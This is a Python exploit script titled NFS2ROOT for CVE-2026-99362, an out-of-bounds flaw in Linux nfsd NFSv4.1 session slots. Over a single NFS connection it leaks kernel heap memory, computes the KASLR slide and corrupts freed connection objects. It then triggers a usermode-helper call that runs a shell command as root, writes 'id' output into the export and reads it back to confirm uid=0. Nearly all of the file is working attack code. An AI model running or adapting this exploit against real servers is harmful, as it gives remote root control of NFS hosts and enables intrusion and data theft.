#!/usr/bin/env python3
"""NFS2ROOT - CVE-2026-99362 (nfsd4_session slot OOB), NFSv4.1 over TCP only.

Usage:  nfs2root_final.py <host> [port]

Everything happens over the NFS connection: the exploit leaks the nfsd heap,
rebuilds the KASLR slide from the leaked page, frees a kmalloc-64 conn, rewrites
it with the usermode-helper request, and triggers it by closing the socket.
The proof is read back over NFS. No SSH, no local file, no hard-coded target.
"""
import os, socket, struct, sys, time, collections

CACHED, NSLOTS, DATALEN = 100, 84, 3840
GROUP_INFO = 0xfffffe0000000008          # fixed cpu_entry_area group_info
POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122
HLO, HHI = 0xffff800000000000, 0xffffc90000000000
MODLO, MODHI = 0xffffffffc0000000, 0xfffffffff0000000
KTEXT, KBASE_RANGE, KSTEP = 0xffffffff81000000, 0x40000000, 0x200000

# _text-relative offsets of pointers that show up in leaked nfsd pages
ANCHORS = (0x1262c0, 0x17d0e40, 0x17d8cc0, 0x1802b20,          # it_real_fn, kbd_handler, class_dir_ktype, input_class
           0x350c0, 0x35180, 0x39740, 0xe3a000, 0xe445c0, 0xe44ee0,
           0xe45700, 0xe457c0, 0xe458e0, 0xe46580, 0xe46fc0, 0xe48fa0,
           0x16521e0, 0x16526e8)
CUMH_OFF, SH_OFF = 0x9cdc0, 0x10753d1     # call_usermodehelper_exec_work, "/bin/sh"

OP_OPEN, OP_PUTROOTFH, OP_LOOKUP, OP_GETFH, OP_PUTFH = 18, 24, 15, 10, 22
OP_DESTROY, OP_CLOSE, OP_READ, OP_SEQUENCE = 44, 39, 25, 53
OP_EXCHANGE_ID, OP_CREATE_SESSION = 42, 43
AUTH_NULL, AUTH_UNIX = 0, 1
EXPORT = (b"srv", b"nfs", b"shared")
PROOF = b"r"


def p32(x): return struct.pack(">I", x & 0xFFFFFFFF)
def p64(x): return struct.pack(">Q", x)
def pad4(n): return (4 - n % 4) % 4
def opaque(b): return p32(len(b)) + b + b"\x00" * pad4(len(b))
def u32(b, o): return struct.unpack_from(">I", b, o)[0]


def rpc(xid, body, flavor):
    if flavor == AUTH_NULL:
        cred = p32(AUTH_NULL) + p32(0)
    else:
        cb = p32(0) + opaque(b"x") + p32(0) + p32(0) + p32(0)
        cred = p32(AUTH_UNIX) + p32(len(cb)) + cb
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1)
            + cred + p32(0) + p32(0) + body)


def compound(tag, ops):
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def chan(cached, slots):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(16) + p32(slots) + p32(0))


def create_session(clid, seq, cached, slots):
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0))


def sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def open_fh(clid, owner):
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid)
            + opaque(owner) + p32(0) + p32(4))


class NFS:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=10)
        self.s.settimeout(25)
        self.xid = 0x70000000 + (os.getpid() & 0xfff)

    def call(self, body, flavor=AUTH_NULL):
        self.xid += 1
        msg = rpc(self.xid, body, flavor)
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4: return None
            n = struct.unpack(">I", h)[0]; last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF; chunk = b""
            while len(chunk) < n:
                part = self.s.recv(n - len(chunk))
                if not part: return None
                chunk += part
            data += chunk
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return None
        off = 20 + ((struct.unpack(">I", data[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(data) or u32(data, off) != 0: return None
        return data[off + 4:]


def walk(r):
    """COMPOUND4res -> (status, [(opnum, op_status, result_offset), ...])."""
    if not r or len(r) < 12: return None, []
    st = u32(r, 0); off = 4
    tl = u32(r, off); off += 4 + tl + pad4(tl)
    n = u32(r, off); off += 4; ops = []
    for _ in range(n):
        if off + 8 > len(r): break
        opn, ost = u32(r, off), u32(r, off + 4); off += 8
        ops.append((opn, ost, off))
        if ost: break
        if opn == OP_SEQUENCE: off += 36
        elif opn in (OP_PUTROOTFH, OP_PUTFH, OP_DESTROY, OP_CLOSE):
            if opn == OP_PUTFH: off += 0
        elif opn == OP_LOOKUP: pass
        elif opn == OP_GETFH:
            l = u32(r, off); off += 4 + l + pad4(l)
        elif opn == OP_READ:
            l = u32(r, off + 4); off += 8 + l + pad4(l)
        elif opn == OP_CREATE_SESSION:
            off += 16 + 8 + 56
        else:
            break
    return st, ops


def corrupt_tag(datalen):
    t = bytearray(64)
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, GROUP_INFO)
    struct.pack_into("<I", t, 57, datalen)
    struct.pack_into("<H", t, 61, 1)
    t[63] = 0x02 | 0x04 | 0x08
    return bytes(t)


def short_tag(group_info):
    t = bytearray(42); t[0] = 0xFA
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, group_info)
    return bytes(t)


def leak_once(nf, sid, j0, seq1, seq2):
    nf.call(compound(corrupt_tag(DATALEN), [sequence(sid, seq1, 1, j0)]))
    r2 = nf.call(compound(short_tag(GROUP_INFO), [sequence(sid, seq2, 1, j0)]))
    st2 = walk(r2)[0]
    if st2 is None: return None
    sc = ((st2 >> 16) & 0xFF) | (((st2 >> 8) & 0xFF) << 8) | ((st2 & 0xFF) << 16) \
         | (((len(short_tag(GROUP_INFO)) >> 24) & 0xFF) << 24)
    for j in range(NSLOTS):
        if j == j0: continue
        rr = nf.call(compound(b"", [sequence(sid, sc, 1, j)]))
        if rr and len(rr) >= DATALEN + 8:
            return sc, rr[-DATALEN:]
    return None


def scan_conns(blob):
    out = []
    for o in range(0, len(blob) - 0x40):
        cb = struct.unpack_from("<Q", blob, o + 0x28)[0]
        if not (MODLO <= cb < MODHI): continue
        xp = struct.unpack_from("<Q", blob, o + 0x10)[0]
        se = struct.unpack_from("<Q", blob, o + 0x30)[0]
        if not (HLO <= xp < HHI and HLO <= se < HHI): continue
        if blob[o + 0x38] > 3: continue
        out.append(dict(o=o, xp=xp, ses=se,
                        nx=struct.unpack_from("<Q", blob, o + 0x18)[0],
                        pr=struct.unpack_from("<Q", blob, o + 0x20)[0],
                        q0=struct.unpack_from("<Q", blob, o)[0],
                        q8=struct.unpack_from("<Q", blob, o + 8)[0]))
    return out


def vote_conn_base(conns):
    v = collections.Counter()
    for c in conns:
        if c['q0'] == POISON1 and c['q8'] == POISON2:      # freed: self-ptr
            own = c['nx'] - 0x18
            if HLO <= own < HHI: v[own - c['o']] += 1
    for a in conns:                                        # live cross-links
        for link in (a['nx'], a['pr']):
            t = link - 0x18
            if not (HLO <= t < HHI): continue
            for b in conns: v[t - b['o']] += 1
    if not v: return None
    base, n = v.most_common(1)[0]
    return base if n >= 2 else None


def vote_slide(blob):
    # the leak window starts at slot->sl_data (slot+0x47): objects are at odd
    # offsets, so pointers must be scanned at every byte offset.
    v = collections.Counter()
    for o in range(0, len(blob) - 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if not (KTEXT <= q < KTEXT + KBASE_RANGE): continue
        for a in ANCHORS:
            s = q - KTEXT - a
            if 0 <= s < KBASE_RANGE and s % KSTEP == 0: v[s] += 1
    if not v: return None
    s, n = v.most_common(1)[0]
    return s if n >= 2 else None


def main():
    if len(sys.argv) < 2:
        print(__doc__.strip()); return 2
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nf = NFS(host, port)
    call = nf.call

    # ---- client, carrier, export file handles
    owner = b"nfs2root-" + os.urandom(8).hex().encode()
    r = call(compound(b"", [p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                            + opaque(owner) + p32(0) + p32(0) + p32(0)]))
    st, ops = walk(r)
    if not ops or ops[0][1]: print("[!] EXCHANGE_ID failed"); return 1
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    carrier = None
    r = call(compound(b"", [create_session(clid, 1, CACHED, 4)]))
    st, ops = walk(r)
    if not ops or ops[0][1]: print("[!] CREATE_SESSION failed"); return 1
    carrier = r[ops[0][2]:ops[0][2] + 16]
    csq = [1]
    def nextcs():
        csq[0] += 1; return csq[0]
    seqn = [0]
    def nextseq():
        seqn[0] += 1; return seqn[0]
    call(compound(b"", [sequence(carrier, nextseq(), 0, 0), p32(58) + p32(0)]))

    def lookup(n): return p32(OP_LOOKUP) + opaque(n)
    r = call(compound(b"G", [sequence(carrier, nextseq(), 0, 0), p32(OP_PUTROOTFH)]
                      + [lookup(x) for x in EXPORT] + [p32(OP_GETFH)]), AUTH_UNIX)
    st, ops = walk(r)
    dirfh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
    if not dirfh: print("[!] export dir not found"); return 1

    # any regular file of the export gives the FH used as OPEN/PUTFH target
    fh = None
    for name in (b"LISEZMOI.txt", PROOF):
        r = call(compound(b"F", [sequence(carrier, nextseq(), 0, 0), p32(OP_PUTFH) + opaque(dirfh),
                                  lookup(name), p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        if fh: break
    if not fh: print("[!] no file handle in export"); return 1
    # ---- wait for the v4 grace period
    for _ in range(40):
        nm = bytearray(64); struct.pack_into("<I", nm, 0x38, 0x47000000)
        st, _ = walk(call(compound(b"g", [sequence(carrier, nextseq(), 0, 0),
                                          p32(OP_PUTFH) + opaque(fh),
                                          open_fh(clid, bytes(nm))]), AUTH_UNIX))
        if st != 10013: break
        time.sleep(5)

    print("[*] client %016x carrier %s" % (clid, carrier.hex()), flush=True)

    # ---- leak loop: slide + conn run
    slide = None; pos_sids = []; found = None; j0_hit = None
    attempts = int(os.environ.get("NFS2ROOT_ATTEMPTS", "24"))
    for at in range(attempts):
        ops = [sequence(carrier, nextseq(), 0, 0)]
        sids = []
        for _ in range(14):
            ops.append(create_session(clid, nextcs(), CACHED, 0))
        ops.append(create_session(clid, nextcs(), CACHED, NSLOTS))
        r = call(compound(b"", ops))
        st, o = walk(r)
        new = [r[x[2]:x[2] + 16] for x in o if x[0] == OP_CREATE_SESSION and not x[1]]
        if len(new) != 15:
            print("[!] attempt %d: %d sessions (%s)" % (at, len(new), st), flush=True)
            break
        pos_sids += new
        victim = new[-1]
        # give every slot a real AUTH_UNIX svc_cred: copy_cred() stores it in
        # the slot, and the OOB window then leaks its group_info/principal.
        for i in range(NSLOTS):
            call(compound(b"", [sequence(victim, 1, 1, i)]), AUTH_UNIX)
        got = None
        for j0 in (41, 42):
            got = leak_once(nf, victim, j0, 2, 3)
            if got: break
        if not got:
            continue
        sc, blob = got
        conns = scan_conns(blob)
        sl = vote_slide(blob)
        base = vote_conn_base(conns)
        if sl is not None and slide is None:
            slide = sl
            print("[*] attempt %d: slide %#x" % (at, sl), flush=True)
        if base is None or not conns:
            print("[*] attempt %d: conns=%d base=none" % (at, len(conns)), flush=True)
            continue
        addr = {base + c['o']: c for c in conns}
        # chain walk from the newest conn (nx == xprt+0x1e0) back through pr
        head = next((a for a, c in addr.items() if c['nx'] == c['xp'] + 0x1e0), None)
        mapping = {}
        if head is not None:
            a, pos = head, len(pos_sids) - 1
            while a in addr and pos >= 0 and a not in mapping:
                mapping[a] = pos_sids[pos]
                prv = addr[a]['pr'] - 0x18
                if prv == addr[a]['xp'] + 0x1e0: break
                a, pos = prv, pos - 1
        heap = sum(1 for o in range(len(blob) - 8)
                   if HLO <= struct.unpack_from("<Q", blob, o)[0] < HHI)
        print("[*] attempt %d: conns=%d base=%s heap=%d slide=%s"
              % (at, len(conns), base and hex(base), heap,
                 slide and hex(slide)), flush=True)
        if slide is None:
            continue
        for x in sorted(addr):
            if x in mapping and x + 0x40 in mapping and x + 0x80 in mapping:
                if mapping[x] != mapping[x + 0x40] != mapping[x + 0x80] != mapping[x]:
                    found = (x, x + 0x40, x + 0x80, addr, mapping, victim, j0)
                    break
        if found:
            print("[*] attempt %d: A/S/T found" % at, flush=True)
            break

    if os.environ.get("NFS2ROOT_RECON"):
        print("[recon] slide=%s triple=%s" % (hex(slide) if slide else None,
                                              bool(found)))
        return 0
    if slide is None:
        print("[!] no KASLR slide from the leak (kernel-image pointers are rare)")
        return 3
    if not found:
        print("[!] no usable A/S/T triple in %d attempts" % attempts)
        return 3

    A, Sa, Ta, addr, mapping, victim, j0 = found
    sids = mapping
    CUMH = KTEXT + CUMH_OFF + slide
    SH = KTEXT + SH_OFF + slide
    print("[+] slide=%#x A=%#x S=%#x T=%#x" % (slide, A, Sa, Ta), flush=True)

    def putfh(f): return p32(OP_PUTFH) + opaque(f)
    def destroy(sid): return p32(OP_DESTROY) + sid

    def spray(layout, vary_off, shift, destroy_sid=None, rounds=8, tag=b"W"):
        n = 0
        for k in range(rounds):
            ops = [sequence(carrier, nextseq(), 0, 0), putfh(fh)]
            if k == 0 and destroy_sid: ops.append(destroy(destroy_sid))
            for i in range(13):
                nm = bytearray(layout)
                struct.pack_into("<I", nm, vary_off,
                                 ((0x01000000 + n + i) << shift) & 0xffffffff)
                ops.append(open_fh(clid, bytes(nm)))
            n += 13
            call(compound(tag, ops), AUTH_UNIX)
        return n

    def reread():
        """Fresh two-shot on the victim and the same j0 -> new window."""
        g = leak_once(nf, victim, j0, 3, 4)
        if not g: return None
        return g[1]

    def read_conn(blob, target, base_now):
        o = target - base_now
        if o < 0 or o + 0x40 > len(blob): return None
        return blob[o:o + 0x40]

    # ---- S, then T (they are freed by DESTROY and reclaimed in the same op)
    def layout_S(s, t): 
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, SH)
        struct.pack_into("<Q", b, 0x08, t)
        struct.pack_into("<Q", b, 0x38, s + 0x38)
        return bytes(b)

    def layout_T(t, cmd):
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, SH)
        struct.pack_into("<Q", b, 0x08, t + 0x20)
        struct.pack_into("<Q", b, 0x10, t + 0x23)
        b[0x20:0x23] = b"-c\x00"
        b[0x23:0x23 + len(cmd)] = cmd
        return bytes(b)

    def layout_A(a, c, s, xp, nx, pr):
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, c['ses'] + 0x98)
        struct.pack_into("<Q", b, 0x08, c['ses'] + 0x98)
        struct.pack_into("<Q", b, 0x10, xp)
        struct.pack_into("<Q", b, 0x18, nx)
        struct.pack_into("<Q", b, 0x20, pr)
        struct.pack_into("<Q", b, 0x28, CUMH)
        struct.pack_into("<Q", b, 0x38, s + 0x28)
        return bytes(b)

    CMD = ("id>" + b"/".join(EXPORT).decode() + "/" + PROOF.decode()).encode()
    spray(layout_S(Sa, Ta), 0x18, 8, destroy_sid=sids[Sa], rounds=8, tag=b"S")
    blob = reread()
    if blob:
        base2 = vote_conn_base(scan_conns(blob)) or base
        cur = read_conn(blob, Sa, base2)
        if cur is None or cur[:8] != p64(SH) or cur[8:16] != p64(Ta):
            print("[!] S write not confirmed", flush=True)
    spray(layout_T(Ta, CMD), 0x38, 0, destroy_sid=sids[Ta], rounds=8, tag=b"T")
    blob = reread()
    base2 = base
    if blob:
        base2 = vote_conn_base(scan_conns(blob)) or base
        cur = read_conn(blob, Ta, base2)
        if cur is None or cur[:8] != p64(SH) or cur[8:16] != p64(Ta + 0x20):
            print("[!] T write not confirmed", flush=True)
        else:
            cA = addr[A]
            print("[*] A links nx=%#x pr=%#x" % (cA['nx'], cA['pr']), flush=True)
    cA = addr[A]
    # refresh A's live links from the last leak when possible
    if blob:
        c2 = None
        for cc in scan_conns(blob):
            if base2 + cc['o'] == A: c2 = cc; break
        if c2: cA = c2

    # ---- forge cr_principal = A in the victim, then free A + reclaim it
    t = bytearray(64)
    struct.pack_into("<I", t, 1, 0xFFFFFFFF); struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, GROUP_INFO)
    struct.pack_into("<Q", t, 33, A)
    struct.pack_into("<I", t, 57, 0); struct.pack_into("<H", t, 61, 1); t[63] = 0x0E
    call(compound(bytes(t), [sequence(victim, 5, 1, j0)]))
    print("[*] writing A then closing", flush=True)
    lay = layout_A(A, cA, Sa, cA['xp'], cA['nx'], cA['pr'])
    spray(lay, 0x30, 0, destroy_sid=victim, rounds=8, tag=b"A")

    time.sleep(0.2)
    try: nf.s.close()
    except Exception: pass
    time.sleep(2.0)

    # ---- read the proof back over NFS (new client, same export)
    try:
        n2 = NFS(host, port)
        r = n2.call(compound(b"", [p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                                    + opaque(b"read-" + os.urandom(6).hex().encode()) + p32(0) + p32(0) + p32(0)]))
        st, ops = walk(r)
        cl2 = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = n2.call(compound(b"", [create_session(cl2, 1, CACHED, 4)]))
        st, ops = walk(r)
        car2 = r[ops[0][2]:ops[0][2] + 16]
        n2.call(compound(b"", [sequence(car2, 1, 0, 0), p32(58) + p32(0)]))
        r = n2.call(compound(b"R", [sequence(car2, 2, 0, 0), p32(OP_PUTROOTFH)]
                             + [lookup(x) for x in EXPORT] + [p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        d2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        r = n2.call(compound(b"Q", [sequence(car2, 3, 0, 0), putfh(d2), lookup(PROOF),
                                    p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        f2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        if not f2:
            print("[!] proof file not visible"); return 1
        r = n2.call(compound(b"O", [sequence(car2, 4, 0, 0), putfh(f2),
                                    open_fh(cl2, b"reader"), p32(OP_READ)]), AUTH_UNIX)
        st, ops = walk(r)
        sid = next((r[o:o + 16] for n, s, o in ops if n == OP_OPEN and not s), None)
        if not sid:
            print("[!] OPEN proof failed"); return 1
        r = n2.call(compound(b"RD", [sequence(car2, 5, 0, 0),
                                     p32(OP_READ) + sid + p64(0) + p32(4096)]), AUTH_UNIX)
        st, ops = walk(r)
        data = b""
        for n, s, o in ops:
            if n == OP_READ and not s:
                ln = u32(r, o + 4); data = r[o + 8:o + 8 + ln]
        print("[*] proof:", data.decode(errors="replace").strip() or "<empty>")
        return 0 if b"uid=0" in data else 1
    except Exception as e:
        print("[!] proof read failed:", e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
